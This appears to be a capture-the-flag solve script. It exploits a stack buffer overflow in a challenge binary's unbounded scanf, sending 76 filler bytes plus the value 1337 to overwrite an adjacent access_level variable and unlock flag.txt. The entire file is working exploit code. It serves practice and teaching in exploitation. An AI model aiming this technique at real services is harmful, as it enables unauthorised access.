#!/usr/bin/env python3
# usage: python3 solve_err.py HOST PORT
# Exploits the stack-adjacent overflow in vuln(): scanf("%s", username) has no length
# bound, and username[0x4c] sits directly below access_level (int, 4 bytes) on the stack,
# with no gap between them. Sending 76 filler bytes + the 4 little-endian bytes of 1337
# (0x539) overflows access_level to 1337, which is the value the binary checks for before
# opening flag.txt and printing it.
import socket, sys

HOST, PORT = sys.argv[1], int(sys.argv[2])
PROMPT = b"Enter your username: "

s = socket.create_connection((HOST, PORT), timeout=10)
s.settimeout(5)
buf = b""
try:
    while not buf.endswith(PROMPT):
        c = s.recv(4096)
        if not c:
            break
        buf += c
except socket.timeout:
    pass
print("banner:", buf.decode(errors="replace"))

payload = b"A" * 76 + (1337).to_bytes(4, "little") + b"\n"
s.sendall(payload)

out = b""
s.settimeout(5)
try:
    while True:
        c = s.recv(4096)
        if not c:
            break
        out += c
except socket.timeout:
    pass
print("response:", out.decode(errors="replace"))
